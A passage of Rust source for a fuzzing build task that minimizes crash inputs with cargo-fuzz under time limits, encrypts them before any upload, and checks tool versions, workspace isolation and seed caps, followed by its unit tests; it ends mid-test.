    for (n, input) in inputs.iter().enumerate() {
        let smallest = minimize(input);
        let line = match (length(&smallest), length(input)) {
            (Some(small), Some(found)) if small < found => sealed_line(
                &format!("{}: its smallest form", n + 1),
                &smallest,
                sealed_dir,
                &format!("{target}-{}-smallest.p7m", n + 1),
                sealing,
            ),
            _ => format!("  {}: tmin found no smaller form", n + 1),
        };
        lines.push(shown(line));
    }
    lines
}

/// The line `label` (`1: a crash`) for `input`, sealed into `sealed_dir` as `name` when a
/// recipient is committed. The line holds the label, the length and the sealed file's SHA-256,
/// and no byte of the input (FZ1). Nothing else is ever written into `sealed_dir`: with no
/// recipient, or a seal that fails, the input is uploaded nowhere (FS4, P6).
fn sealed_line(
    label: &str,
    input: &Path,
    sealed_dir: &Path,
    name: &str,
    sealing: &Sealing,
) -> String {
    let Ok(bytes) = fs::read(input) else {
        return format!("  {label} whose input could not be read; nothing is uploaded");
    };
    let len = bytes.len();
    let Some(recipient) = &sealing.recipient else {
        return format!(
            "  {label}, {len} bytes; not uploaded: no recipient certificate is committed"
        );
    };
    let sealed = sealed_dir.join(name);
    let done = fs::create_dir_all(sealed_dir)
        .map_err(|e| format!("fuzz: {}: {e}", sealed_dir.display()))
        .and_then(|()| seal::seal(&sealing.openssl, recipient, input, &sealed, &sealing.hidden))
        .and_then(|()| fs::read(&sealed).map_err(|e| format!("fuzz: {}: {e}", sealed.display())));
    match done {
        Ok(sealed_bytes) => format!(
            "  {label}, {len} bytes, sealed as {name}, SHA-256 {}",
            crate::reproducible::hex(&intuence_crypto::Sha256::digest(&sealed_bytes), "")
        ),
        Err(e) => {
            let _ = fs::remove_file(&sealed);
            format!("  {label}, {len} bytes; not uploaded: {e}")
        }
    }
}

/// How long `tmin` may minimize one input, by the clock. It is stopped there, with everything
/// beneath it, and the forms it made by then are taken: the job keeps time to upload (R2).
const TMIN_SECONDS: u64 = 120;

/// Minimizes a failing input with `cargo fuzz tmin`, its output hidden, with the run's own
/// `-timeout` and `-rss_limit_mb` and within [`TMIN_SECONDS`] (R2), and returns the smallest form
/// found (the ruling on Q8), or the input itself. `tmin` starts the fuzz target: the other place
/// `host_tools::FUZZ_RUNS` lists (decision item 365).
///
/// cargo-fuzz writes each smaller form into the fuzz folder's own `artifacts/<target>`, whatever
/// folder the input is in. The forms this call made, and only those, are moved beside the input
/// ([`smallest_made`]); the audit searches both places (R8).
///
/// `run` runs `tmin`'s command within its bound: [`bounded`] in a run, and in a test something
/// that notes what it was given (RR4).
fn minimize(
    root: &Path,
    target: Target,
    input: &Path,
    hidden_log: &Path,
    run: &dyn Fn(&mut Command, &str, Duration) -> Ended,
) -> PathBuf {
    let made_in = root.join(FUZZ_DIR).join("artifacts").join(target.name);
    let before = minimized_in(&made_in);
    let mut c = tmin_command(root, target, input);
    if let Ok(c) = hidden(&mut c, hidden_log) {
        run(
            c,
            &format!("cargo fuzz tmin {}", target.name),
            Duration::from_secs(TMIN_SECONDS),
        );
    }
    smallest_made(&made_in, &before, input)
}

/// `cargo fuzz tmin` of `input` on `target`, with the run's own `-timeout` and `-rss_limit_mb`
/// (R2, RR4).
fn tmin_command(root: &Path, target: Target, input: &Path) -> Command {
    let mut c = offline(cargo());
    c.args(["fuzz", "tmin", "--fuzz-dir"])
        .arg(root.join(FUZZ_DIR))
        .args(["--sanitizer", "none", "--runs", "2000", target.name])
        .arg(input)
        .arg("--")
        .arg(format!("-timeout={TIMEOUT_SECONDS}"))
        .arg(format!("-rss_limit_mb={RSS_LIMIT_MB}"));
    c
}

/// How a command run by [`bounded`] ended.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Ended {
    /// By itself, with success.
    Passed,
    /// By itself with a failure, or it could not be started or waited for.
    Failed,
    /// At its bound, stopped with everything beneath it.
    Stopped,
}

/// Runs `command` until it ends or `bound` has passed, when it is stopped with everything beneath
/// it; how it ended. `shown` names it in what is printed, and holds no input.
fn bounded(command: &mut Command, shown: &str, bound: Duration) -> Ended {
    let Ok(child) = command.spawn() else {
        println!("xtask: fuzz: `{shown}` could not be started");
        return Ended::Failed;
    };
    let mut running = Running::new(child, shown);
    let start = Instant::now();
    loop {
        match running.child().try_wait() {
            Ok(Some(_)) => {
                return match running.wait() {
                    Ok(status) if status.success() => Ended::Passed,
                    _ => Ended::Failed,
                };
            }
            Ok(None) if start.elapsed() < bound => thread::sleep(Duration::from_millis(100)),
            _ => {
                let said = running.stop_after(format!(
                    "`{shown}` ran past its bound of {} s",
                    bound.as_secs()
                ));
                println!("xtask: fuzz: {said}");
                return Ended::Stopped;
            }
        }
    }
}

/// The smallest of `input` and the forms `tmin` made in `made_in` that `before` did not list,
/// each of those moved beside `input` first. A form that was there before, or that another input
/// left beside this one, is never taken for this input's.
fn smallest_made(made_in: &Path, before: &[PathBuf], input: &Path) -> PathBuf {
    let Some(dir) = input.parent() else {
        return input.to_path_buf();
    };
    minimized_in(made_in)
        .into_iter()
        .filter(|p| !before.contains(p))
        .filter_map(|p| moved_into(&p, dir))
        .chain(std::iter::once(input.to_path_buf()))
        .filter_map(|p| fs::metadata(&p).ok().map(|m| (m.len(), p)))
        .min_by_key(|(len, _)| *len)
        .map_or_else(|| input.to_path_buf(), |(_, p)| p)
}

/// The files `tmin` names `minimized-from-…` in `dir`.
fn minimized_in(dir: &Path) -> Vec<PathBuf> {
    fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| {
            p.file_name()
                .and_then(|n| n.to_str())
                .is_some_and(|n| n.starts_with("minimized-from-"))
        })
        .collect()
}

/// Moves `from` into `dir` under its own name, or under that name with `.1`, `.2`, … after it if
/// a file has it: a move never overwrites (R8). It moves by a copy and a removal if a rename
/// cannot. Where it went, if it moved.
fn moved_into(from: &Path, dir: &Path) -> Option<PathBuf> {
    let name = from.file_name()?.to_str()?;
    let to = (0u32..)
        .map(|n| match n {
            0 => dir.join(name),
            n => dir.join(format!("{name}.{n}")),
        })
        .find(|p| fs::symlink_metadata(p).is_err())?;
    if fs::rename(from, &to).is_ok() {
        return Some(to);
    }
    fs::copy(from, &to).ok()?;
    let _ = fs::remove_file(from);
    Some(to)
}

/// Fails if cargo-fuzz is missing or is not the recorded release.
fn check_version() -> Result {
    let out = cargo()
        .args(["fuzz", "--version"])
        .output()
        .map_err(|e| format!("fuzz: cannot start cargo: {e}"))?;
    let text = String::from_utf8_lossy(&out.stdout);
    if version_ok(&text) {
        Ok(())
    } else {
        Err(format!(
            "fuzz: cargo-fuzz is `{}`, and {CARGO_FUZZ} is the release recorded for TASKS item \
             144: `cargo install --locked cargo-fuzz --version 0.13.2`",
            text.trim()
        ))
    }
}

fn version_ok(text: &str) -> bool {
    text.trim() == CARGO_FUZZ
}

/// Fails if the repository's workspace resolves a crate only the fuzz workspace may take.
fn check_isolation(root_lock: &str) -> Result {
    let named: Vec<&str> = root_lock
        .lines()
        .filter_map(|l| l.trim().strip_prefix("name = \""))
        .filter_map(|l| l.strip_suffix('"'))
        .filter(|n| HOST_ONLY.contains(n))
        .collect();
    if named.is_empty() {
        Ok(())
    } else {
        Err(format!(
            "fuzz: the repository's Cargo.lock resolves {}, which only tests/fuzz may take \
             (CLAUDE.md §5: host-only, and nothing that ships depends on them)",
            named.join(" and ")
        ))
    }
}

/// The size of each target's committed seeds, by target directory name.
fn seed_sizes(root: &Path) -> Result<Vec<(String, u64)>> {
    let mut sizes = Vec::new();
    let dir = root.join(SEEDS_DIR);
    for entry in fs::read_dir(&dir).map_err(|e| format!("fuzz: {}: {e}", dir.display()))? {
        let entry = entry.map_err(|e| format!("fuzz: {}: {e}", dir.display()))?;
        let mut total = 0u64;
        for file in fs::read_dir(entry.path()).into_iter().flatten().flatten() {
            total += file.metadata().map(|m| m.len()).unwrap_or(0);
        }
        sizes.push((entry.file_name().to_string_lossy().into_owned(), total));
    }
    sizes.sort();
    Ok(sizes)
}

/// Fails if a target's seeds pass [`SEEDS_PER_TARGET`], all of them [`SEEDS_TOTAL`], or a
/// directory names no target.
fn check_seeds(sizes: &[(String, u64)]) -> Result {
    let mut total = 0u64;
    for (name, size) in sizes {
        if !TARGETS.iter().any(|t| t.name == name) {
            return Err(format!("fuzz: {SEEDS_DIR}/{name} is not a target's seeds"));
        }
        if *size > SEEDS_PER_TARGET {
            return Err(format!(
                "fuzz: {SEEDS_DIR}/{name} holds {size} bytes, past the cap of {SEEDS_PER_TARGET}"
            ));
        }
        total += size;
    }
    if total > SEEDS_TOTAL {
        return Err(format!(
            "fuzz: the seeds hold {total} bytes in all, past the cap of {SEEDS_TOTAL}"
        ));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_request_is_read_and_a_long_local_run_refused() {
        let vnbf = TARGETS[0];
        assert_eq!(parse(&["list"], false), Ok(Request::List));
        assert_eq!(
            parse(&["vnbf_image"], false),
            Ok(Request::Run {
                target: vnbf,
                seconds: DEFAULT_SECONDS
            })
        );
        assert_eq!(
            parse(&["vnbf_image", "--seconds", "300"], false),
            Ok(Request::Run {
                target: vnbf,
                seconds: 300
            })
        );
        assert!(parse(&["vnbf_image", "--seconds", "301"], false).is_err());
        assert_eq!(
            parse(&["vnbf_image", "--seconds", "600"], true),
            Ok(Request::Run {
                target: vnbf,
                seconds: 600
            })
        );
        assert!(parse(&["vnbf_image", "--seconds", "0"], true).is_err());
        assert!(parse(&["vnbf_image", "--seconds", "ten"], true).is_err());
        assert!(parse(&["no_such_target"], false).is_err());
        assert!(
            parse(&[CONTROL], false).is_err(),
            "the control is not a target to fuzz"
        );
        assert_eq!(
            parse(&["replay", "aml", "x/crash-1"], false),
            Ok(Request::Replay {
                target: TARGETS[7],
                input: PathBuf::from("x/crash-1")
            })
        );
        assert!(parse(&[], false).is_err());
    }

    #[test]
    fn the_recorded_release_is_the_only_one_taken() {
        assert!(version_ok("cargo-fuzz 0.13.2\n"));
        assert!(!version_ok("cargo-fuzz 0.13.3\n"));
        assert!(!version_ok("error: no such command: `fuzz`"));
    }

    #[test]
    fn the_workspace_resolves_no_fuzzing_crate() {
        let lock = fs::read_to_string(repo_root().join("Cargo.lock")).unwrap();
        assert_eq!(check_isolation(&lock), Ok(()));
        // Planted: the same lock with libfuzzer-sys in it is refused.
        let planted =
            format!("{lock}\n[[package]]\nname = \"libfuzzer-sys\"\nversion = \"0.4.13\"\n");
        assert!(check_isolation(&planted).is_err());
        let planted = format!("{lock}\n[[package]]\nname = \"arbitrary\"\nversion = \"1.5.0\"\n");
        assert!(check_isolation(&planted).is_err());
    }

    #[test]
    fn the_fuzz_workspace_is_its_own_and_lists_every_target() {
        let root = repo_root();
        let workspace = fs::read_to_string(root.join("Cargo.toml")).unwrap();
        let members = workspace
            .split("\nmembers = [")
            .nth(1)
            .and_then(|m| m.split(']').next())
            .unwrap();
        assert!(
            !members.contains("tests/fuzz"),
            "the repository's workspace must not list the fuzz crates"
        );
        assert!(
            workspace.contains("\nexclude = [\"tests/fuzz\"]"),
            "the repository's workspace excludes the fuzz workspace by name"
        );
        let fuzz = fs::read_to_string(root.join(FUZZ_DIR).join("Cargo.toml")).unwrap();
        assert!(
            fuzz.contains("\n[workspace]\n"),
            "tests/fuzz is a workspace of its own"
        );
        for t in TARGETS {
            assert!(
                fuzz.contains(&format!(
                    "name = \"{}\"\npath = \"targets/{}.rs\"",
                    t.name, t.name
                )),
                "tests/fuzz/Cargo.toml has no [[bin]] for {}",
                t.name
            );
            assert!(
                root.join(FUZZ_DIR)
                    .join("targets")
                    .join(format!("{}.rs", t.name))
                    .is_file()
            );
            if let Some(dict) = t.dict {
                assert!(
                    root.join(FUZZ_DIR).join(dict).is_file(),
                    "{dict} is missing"
                );
            }
        }
        // A target's own control has a [[bin]] and a file of its own, is not a target to fuzz,
        // and calls the target's harness function with `_planted` added: so the target's file
        // must call that function itself, or its run would fuzz something else.
        for t in TARGETS {
            let Some(control) = t.control else {
                continue;
            };
            assert!(
                fuzz.contains(&format!(
                    "name = \"{control}\"\npath = \"targets/{control}.rs\""
                )),
                "tests/fuzz/Cargo.toml has no [[bin]] for the control {control}"
            );
            let targets = root.join(FUZZ_DIR).join("targets");
            let planted = fs::read_to_string(targets.join(format!("{control}.rs"))).unwrap();
            let own = fs::read_to_string(targets.join(format!("{}.rs", t.name))).unwrap();
            assert!(
                parse(&[control], false).is_err(),
                "the control {control} is not a target to fuzz"
            );
            let call = planted
                .lines()
                .find(|l| l.contains("_planted("))
                .map(|l| l.trim().trim_end_matches(';').replace("_planted(", "("))
                .unwrap_or_else(|| panic!("{control} calls no `_planted` function"));
            assert!(
                own.contains(&call),
                "{} does not call `{call}`, the function its control plants",
                t.name
            );
        }
        // Every [[bin]] but the smoke targets and the targets' controls is a target here.
        for line in fuzz.lines().filter_map(|l| l.strip_prefix("name = \"")) {
            let name = line.trim_end_matches('"');
            if name.starts_with("intuence-fuzz")
                || name.starts_with("smoke_")
                || TARGETS.iter().any(|t| t.control == Some(name))
            {
                continue;
            }
            assert!(
                TARGETS.iter().any(|t| t.name == name),
                "{name} is not in TARGETS"
            );
        }
    }

    #[test]
    fn the_seeds_are_within_their_caps() {
        let sizes = seed_sizes(&repo_root()).unwrap();
        assert_eq!(check_seeds(&sizes), Ok(()));
        assert!(!sizes.is_empty(), "no seeds are committed");
        // Planted: one target past its cap, all past theirs, and a directory of no target.
        assert!(check_seeds(&[("aml".into(), SEEDS_PER_TARGET + 1)]).is_err());
        let many: Vec<(String, u64)> = TARGETS
            .iter()
            .map(|t| (t.name.to_string(), SEEDS_PER_TARGET))
            .collect();
        assert!(check_seeds(&many).is_err());
        assert!(check_seeds(&[("elsewhere".into(), 1)]).is_err());
    }

    #[test]
    fn every_seed_fits_its_target_s_largest_input() {
        // libFuzzer cuts a seed longer than `-max_len` without a word, so a committed input
        // would stop being itself.
        let root = repo_root();
        for t in TARGETS {
            let dir = root.join(SEEDS_DIR).join(t.name);
            for file in fs::read_dir(&dir).unwrap().flatten() {
                let len = file.metadata().unwrap().len();
                assert!(
                    usize::try_from(len).is_ok_and(|n| n <= t.max_len),
                    "{} is {len} bytes, past {}'s max_len of {}",
                    file.path().display(),
                    t.name,
                    t.max_len
                );
            }
        }
    }

    #[test]
    fn ci_fuzzes_every_target_and_nothing_else() {
        let ci = fs::read_to_string(repo_root().join(".github/workflows/ci.yml")).unwrap();
        let job = ci
            .split("\n  fuzz:\n")
            .nth(1)
            .expect("ci.yml has a job `fuzz`");
        let listed: Vec<&str> = job
            .split("\n        target:\n")
            .nth(1)
            .expect("the job `fuzz` has a matrix of targets")
            .lines()
            .map_while(|l| l.strip_prefix("          - "))
            .collect();
        let names: Vec<&str> = TARGETS.iter().map(|t| t.name).collect();
        assert_eq!(listed, names, "CI's fuzz matrix is not TARGETS, in order");
    }

    #[test]
    fn a_target_s_control_is_judged_by_what_it_kept_and_replayed() {
        let crash = PathBuf::from("a/crash-1");
        let oom = PathBuf::from("a/oom-2");
        let timeout = PathBuf::from("a/timeout-3");
        // The run: a crash only if the run failed on one.
        assert_eq!(
            control_crash(true, &[crash.clone(), timeout.clone()]),
            Ok(crash.as_path())
        );
        assert_eq!(
            control_crash(true, std::slice::from_ref(&oom)),
            Err(ControlMiss::NotACrash)
        );
        assert_eq!(control_crash(true, &[timeout]), Err(ControlMiss::NotACrash));
        assert_eq!(control_crash(true, &[]), Err(ControlMiss::NotReached));
        assert_eq!(control_crash(false, &[]), Err(ControlMiss::NotReached));
        assert_eq!(control_crash(false, &[crash]), Err(ControlMiss::NotReached));
        // The control's replay: failed, with its own plant's message.
        let message = "panicked at harness/src/mldsa.rs:207:5:\nplanted (mldsa65_finds): z";
        assert!(plant_shown(true, message, "mldsa65_finds"));
        assert!(!plant_shown(false, message, "mldsa65_finds"));
        assert!(!plant_shown(true, message, "other_finds"));
        assert!(!plant_shown(
            true,
            "ML-DSA-65 refused a committed vector",
            "mldsa65_finds"
        ));
        // The target's replay.
        assert_eq!(control_outcome(true, true), ControlOutcome::ThePlants);
        assert_eq!(control_outcome(true, false), ControlOutcome::Finding);
        assert_eq!(control_outcome(false, false), ControlOutcome::Finding);
        assert_eq!(control_outcome(false, true), ControlOutcome::Unexplained);
    }

    #[test]
    fn a_run_s_options_carry_the_limits() {
        let o = options(TARGETS[7], Path::new("/r"), 180, Path::new("/a"));
        assert!(o.contains(&"-max_total_time=180".to_string()));
        assert!(o.contains(&format!("-timeout={TIMEOUT_SECONDS}")));
        assert!(o.contains(&format!("-rss_limit_mb={RSS_LIMIT_MB}")));
        assert!(o.contains(&"-artifact_prefix=/a/".to_string()));
        assert!(
            o.iter()
                .any(|x| x.starts_with("-dict=") && x.ends_with("aml.dict"))
        );
        assert!(
            options(TARGETS[0], Path::new("/r"), 1, Path::new("/a"))
                .iter()
                .all(|x| !x.starts_with("-dict="))
        );
    }

    #[test]
    fn only_libfuzzer_s_failure_files_are_findings() {
        let dir = target_dir().join("xtask").join("fuzz-findings-test");
        fresh(&dir).unwrap();
        for name in [
            "crash-1",
            "timeout-2",
            "oom-3",
            "leak-4",
            "minimized-from-1",
            "slow-unit-5",
        ] {
            fs::write(dir.join(name), b"x").unwrap();
        }
        let found: Vec<String> = findings(&dir)
            .iter()
            .map(|p| p.file_name().unwrap().to_string_lossy().into_owned())
            .collect();
        assert_eq!(found, ["crash-1", "leak-4", "oom-3", "timeout-2"]);
    }

    #[test]
    fn an_audit_is_asked_for_and_a_replay_is_refused_in_ci() {
        assert_eq!(
            parse(&["audit", "out.txt"], true),
            Ok(Request::Audit {
                output: PathBuf::from("out.txt")
            })
        );
        assert!(parse(&["replay", "aml", "x/crash-1"], true).is_err());
        assert!(parse(&["replay", "aml", "x/crash-1"], false).is_ok());
    }

    #[test]
    fn a_finding_s_kind_and_count_come_from_names_and_named_numbers() {
        assert_eq!(kind(Path::new("a/crash-1")), Some("crash"));
        assert_eq!(kind(Path::new("a/timeout-2")), Some("timeout"));
        assert_eq!(kind(Path::new("a/oom-3")), Some("oom"));
        assert_eq!(kind(Path::new("a/leak-4")), Some("leak"));
        assert_eq!(kind(Path::new("a/minimized-from-1")), None);
        assert_eq!(
            executions("#1 INITED\nstat::number_of_executed_units: 1234\nstat::peak_rss_mb: 50\n"),
            Some(1234)
        );
        assert_eq!(
            executions("stat::number_of_executed_units: 1\nstat::number_of_executed_units: 2\n"),
            Some(2)
        );
        // Only digits, from that field alone (FS3).
        assert_eq!(executions("stat::number_of_executed_units: 12ab\n"), None);
        assert_eq!(executions("0x43,0x54,\nBase64: Q1RSTA==\n"), None);
    }

    #[test]
    fn a_child_s_output_goes_to_the_hidden_log_and_nowhere_else() {
        let dir = target_dir().join("xtask").join("fuzz-hidden-test");
        fresh(&dir).unwrap();
        let log = dir.join("hidden.log");
        fs::write(&log, b"").unwrap();
        let mut child = Command::new("/bin/sh");
        child.args([
            "-c",
            "printf 'out:%s\\n' CTRL; printf 'err:%s\\n' CTRL >&2; cat",
        ]);
        let out = hidden(&mut child, &log).unwrap().output().unwrap();
        assert!(out.status.success());
        assert!(
            out.stdout.is_empty() && out.stderr.is_empty(),
            "the child's output reached its parent"
        );
        let kept = fs::read_to_string(&log).unwrap();
        assert!(
            kept.contains("out:CTRL") && kept.contains("err:CTRL"),
            "{kept}"
        );
    }

    #[test]
    fn tmin_s_forms_are_moved_beside_their_input_and_no_other_is_taken() {
        let work = crate::target_dir().join("xtask").join("fuzz-tmin-forms");
        let _ = fs::remove_dir_all(&work);
        let (beside, made_in) = (work.join("artifacts"), work.join("made"));
        fs::create_dir_all(&beside).unwrap();
        fs::create_dir_all(&made_in).unwrap();
        let input = beside.join("crash-1111111111111111111111111111111111111111");
        fs::write(&input, [7u8; 40]).unwrap();
        // Another input's form, already beside this one, and an older form tmin left.
        fs::write(beside.join("minimized-from-another"), [1u8; 2]).unwrap();
        fs::write(made_in.join("minimized-from-older"), [2u8; 3]).unwrap();
        let before = minimized_in(&made_in);
        assert_eq!(
            smallest_made(&made_in, &before, &input),
            input,
            "nothing new: the input"
        );
        // What this call's tmin made: two forms, and a file that is not one.
        fs::write(made_in.join("minimized-from-first"), [3u8; 20]).unwrap();
        fs::write(made_in.join("minimized-from-second"), [4u8; 10]).unwrap();
        fs::write(made_in.join("crash-other"), [5u8; 1]).unwrap();
        // A file beside the input with the name of one of them: never overwritten (R8).
        fs::write(beside.join("minimized-from-first"), [6u8; 3]).unwrap();
        let smallest = smallest_made(&made_in, &before, &input);
        assert_eq!(smallest, beside.join("minimized-from-second"));
        assert_eq!(fs::read(&smallest).unwrap(), [4u8; 10]);
        assert_eq!(
            fs::read(beside.join("minimized-from-first")).unwrap(),
            [6u8; 3]
        );
        assert_eq!(
            fs::read(beside.join("minimized-from-first.1")).unwrap(),
            [3u8; 20]
        );
        assert!(!made_in.join("minimized-from-first").exists());
        assert!(!made_in.join("minimized-from-second").exists());
        assert!(made_in.join("minimized-from-older").is_file());
        assert!(made_in.join("crash-other").is_file());
        let _ = fs::remove_dir_all(&work);
    }

    #[test]
    fn only_a_sealed_file_is_left_to_upload_and_its_line_shows_no_input() {
        let (key, cert) = seal::tests::pair();
        let dir = target_dir().join("xtask").join("fuzz-sealed-line-test");
        fresh(&dir).unwrap();
        let input = dir.join("crash-0123456789abcdef0123456789abcdef01234567");
        let bytes = b"CTRL\x00\x01\x02\x03\xfe\xff smoke input".to_vec();
        fs::write(&input, &bytes).unwrap();
        let sealed_dir = dir.join(SEALED);
        let sealing = |recipient: Option<seal::Recipient>| Sealing {
            openssl: seal::find_openssl().unwrap(),
            recipient,
            hidden: dir.join("hidden.log"),
        };
        let shows_input = |line: &str| {
            audit::forms("crash-0123456789abcdef0123456789abcdef01234567", &bytes)
                .iter()
                .any(|(_, text)| line.as_bytes().windows(text.len()).any(|w| w == text))
        };
        let left = || fs::read_dir(&sealed_dir).map_or(0, |d| d.count());
        // No recipient: uploaded nowhere.
        let line = sealed_line(
            "1: a crash",
            &input,
            &sealed_dir,
            "aml-1.p7m",
            &sealing(None),
        );
        assert!(
            line.contains("not uploaded") && !shows_input(&line),
            "{line}"
        );
        assert_eq!(left(), 0);
        // A seal that fails leaves nothing behind, and never the input in the clear (P6).
        let mut missing = seal::recipient_of(cert);
        missing.path = dir.join("no-such-recipient.pem");
        let line = sealed_line(
            "1: a crash",
            &input,
            &sealed_dir,
            "aml-1.p7m",
            &sealing(Some(missing)),
        );
        assert!(
            line.contains("not uploaded") && !shows_input(&line),
            "{line}"
        );
        assert_eq!(left(), 0, "a failed seal left a file to upload");
        // Sealed: one file, which opens to the input and is not it.
        let line = sealed_line(
            "2: a crash",
            &input,
            &sealed_dir,
            "aml-2.p7m",
            &sealing(Some(seal::recipient_of(cert))),
        );
        assert!(
            line.contains("2: a crash, 22 bytes, sealed as aml-2.p7m") && !shows_input(&line),
            "{line}"
        );
        assert_eq!(left(), 1);
        let sealed = fs::read(sealed_dir.join("aml-2.p7m")).unwrap();
        assert!(!sealed.windows(bytes.len()).any(|w| w == bytes.as_slice()));
        let opened = seal::tests::open(
            &sealed_dir.join("aml-2.p7m"),
            key,
            cert,
            &dir.join("opened"),
        );
        assert_eq!(opened.as_deref(), Ok(bytes.as_slice()));
    }

    #[test]
    fn each_input_is_sealed_as_found_before_tmin_starts() {
        // R2: every input's sealed file exists before `tmin` starts on any of them; then the
        // smallest form is sealed too, when it is smaller.
        let (key, cert) = seal::tests::pair();
        let dir = target_dir().join("xtask").join("fuzz-report-order");
        fresh(&dir).unwrap();
        let (artifacts, sealed_dir) = (dir.join("artifacts"), dir.join(SEALED));
        fs::create_dir_all(&artifacts).unwrap();
        let inputs = [
            artifacts.join("crash-1111111111111111111111111111111111111111"),
            artifacts.join("timeout-2222222222222222222222222222222222222222"),
        ];
        fs::write(&inputs[0], b"CTRL the first input, as found").unwrap();
        fs::write(&inputs[1], b"the second input, as it was found").unwrap();
        let smallest = artifacts.join("minimized-from-1111111111111111111111111111111111111111");
        let sealing = Sealing {
            openssl: seal::find_openssl().unwrap(),
            recipient: Some(seal::recipient_of(cert)),
            hidden: dir.join("hidden.log"),
        };
        let minimized = std::cell::RefCell::new(Vec::new());
        let lines = report_with("aml", &inputs, &sealed_dir, &sealing, &|input| {
            assert!(
                sealed_dir.join("aml-1.p7m").is_file() && sealed_dir.join("aml-2.p7m").is_file(),
                "tmin started before every input was sealed as found"
            );
            minimized.borrow_mut().push(input.to_path_buf());
            if input == inputs[0] {
                fs::write(&smallest, b"CTRL").unwrap();
                smallest.clone()
            } else {
                input.to_path_buf()
            }
        });
        assert_eq!(*minimized.borrow(), inputs);
        let expected = [
            "  1: a crash, 30 bytes, sealed as aml-1.p7m, SHA-256 ",
            "  2: a timeout, 33 bytes, sealed as aml-2.p7m, SHA-256 ",
            "  1: its smallest form, 4 bytes, sealed as aml-1-smallest.p7m, SHA-256 ",
            "  2: tmin found no smaller form",
        ];
        assert_eq!(lines.len(), expected.len(), "{lines:?}");
        for (line, start) in lines.iter().zip(expected) {
            assert!(line.starts_with(start), "{line}");
        }
        let opened =
            |name: &str| seal::tests::open(&sealed_dir.join(name), key, cert, &dir.join("opened"));
        assert_eq!(opened("aml-1.p7m"), Ok(fs::read(&inputs[0]).unwrap()));
        assert_eq!(opened("aml-2.p7m"), Ok(fs::read(&inputs[1]).unwrap()));
        assert_eq!(opened("aml-1-smallest.p7m"), Ok(b"CTRL".to_vec()));
        assert_eq!(fs::read_dir(&sealed_dir).unwrap().count(), 3);
    }

    #[test]
    fn a_control_s_findings_are_kept_as_the_target_s_and_its_sealed_folder_emptied() {
        // R9: what is sealed with a control's finding is that finding's alone.
        let target = target("t290-keep-test", 16);
        let work = target_dir().join("fuzz").join(target.name);
        let _ = fs::remove_dir_all(&work);
        for dir in ["artifacts", SEALED, "found"] {
            fs::create_dir_all(work.join(dir)).unwrap();
        }
        fs::write(work.join(SEALED).join("t290-keep-test-1.p7m"), b"stale").unwrap();
        fs::write(work.join("artifacts").join("crash-old"), b"old").unwrap();
        let found = work
            .join("found")
            .join("timeout-5555555555555555555555555555555555555555");
        fs::write(&found, b"found").unwrap();
        let kept = kept_as_target_s(target, std::slice::from_ref(&found)).unwrap();
        assert_eq!(
            kept,
            [work
                .join("artifacts")
                .join("timeout-5555555555555555555555555555555555555555")]
        );
        assert_eq!(fs::read(&kept[0]).unwrap(), b"found");
        assert_eq!(fs::read_dir(work.join(SEALED)).unwrap().count(), 0);
        assert_eq!(fs::read_dir(work.join("artifacts")).unwrap().count(), 1);
        let _ = fs::remove_dir_all(&work);
    }

    #[test]
    fn a_wrong_pin_stops_the_run_before_openssl_is_looked_for() {
        // R13, FS4's order: the recipient is checked before OpenSSL is found or started.
        let (_, cert) = seal::tests::pair();
        let root = target_dir().join("xtask").join("fuzz-sealing-order");
        fresh(&root.join(FUZZ_DIR)).unwrap();
        let looked = std::cell::Cell::new(0);
        let find = || {
            looked.set(looked.get() + 1);
            seal::find_openssl()
        };
        // Neither a certificate nor a pin: OpenSSL is found, and nothing will be sealed.
        let none = sealing_for(&root, None, "sealing-order-test", find).unwrap();
        assert!(none.recipient.is_none());
        assert_eq!(looked.get(), 1);
        // A certificate with no pin, or with another pin: stopped before OpenSSL is looked for.
        fs::copy(cert, root.join(seal::RECIPIENT)).unwrap();
        let wrong = "0".repeat(64);
        for pin in [None, Some(wrong.as_str())] {
            assert!(sealing_for(&root, pin, "sealing-order-test", find).is_err());
        }
        assert_eq!(
            looked.get(),
            1,
            "OpenSSL was looked for before the pin was checked"
        );
    }

    #[test]
    fn tmin_is_stopped_at_its_bound_with_what_it_started() {
        // R2: a `tmin` that does not end is stopped at its bound, with its children (RR4).
        let dir = target_dir().join("xtask").join("fuzz-bounded");
        fresh(&dir).unwrap();
        let noted = dir.join("background");
        let start = Instant::now();
        let mut slow = Command::new("/bin/sh");
        slow.arg("-c").arg(format!(
            "sleep 60 & echo $! > '{}'; sleep 60; wait",
            noted.display()
        ));
        assert_eq!(
            bounded(&mut slow, "a slow child", Duration::from_secs(1)),
            Ended::Stopped
        );
        assert!(
            start.elapsed() < Duration::from_secs(30),
            "{:?}",
            start.elapsed()
        );
        // The child's own child, the background `sleep`, is gone too.
        let pid = fs::read_to_string(&noted).unwrap().trim().to_string();
        let alive = || {
            Command::new("kill")
                .args(["-0", &pid])
                .stderr(Stdio::null())
                .status()
                .is_ok_and(|s| s.success())
        };
        let gone = (0..50).any(|_| {
            let alive = alive();
            if alive {
                thread::sleep(Duration::from_millis(100));
            }
            !alive
        });
        if !gone {
            // Under a control that leaves it, end it here, so that no test leaves a process behind.
            let _ = Command::new("kill").args(["-9", &pid]).status();
        }
        assert!(gone, "the slow child's own child {pid} was left running");
        for (code, ended) in [("exit 0", Ended::Passed), ("exit 3", Ended::Failed)] {
            let mut quick = Command::new("/bin/sh");
            quick.args(["-c", code]);
            assert_eq!(
                bounded(&mut quick, "a quick child", Duration::from_secs(30)),
                ended
            );
        }
    }

    #[test]
    fn tmin_runs_with_the_run_s_limits_through_bounded() {
        // RR4: `minimize` gives `tmin`'s command, with the run's own limits, to what runs it within
        // a bound of at most 120 s; in a run that is `bounded`.
        let dir = target_dir().join("xtask").join("fuzz-tmin-command");
        fresh(&dir).unwrap();
        let input = dir.join("crash-1");
        fs::write(&input, b"an input").unwrap();
        let given = std::cell::RefCell::new(Vec::new());
        let note = |c: &mut Command, shown: &str, bound: Duration| {
            let args: Vec<String> = c
                .get_args()
                .map(|a| a.to_string_lossy().into_owned())
                .collect();
            given.borrow_mut().push((args, shown.to_string(), bound));
            Ended::Passed
        };
        let smallest = minimize(
            &dir.join("root"),
            TARGETS[7],
            &input,
            &dir.join("hidden.log"),
            &note,
        );
        assert_eq!(smallest, input);
        let given = given.into_inner();
        let [(args, shown, bound)] = &given[..] else {
